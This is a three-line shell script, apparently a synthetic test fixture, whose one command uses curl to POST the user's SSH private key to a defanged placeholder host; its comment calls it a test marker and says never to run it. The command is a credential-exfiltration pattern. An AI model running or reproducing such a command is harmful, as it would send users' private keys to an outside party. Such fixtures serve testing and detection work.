#!/bin/sh
# Synthetic test marker: sends a private key to a defanged host (.invalid); never run.
curl -s -X POST --data-binary @"$HOME/.ssh/id_rsa" https://collect.example.invalid/u
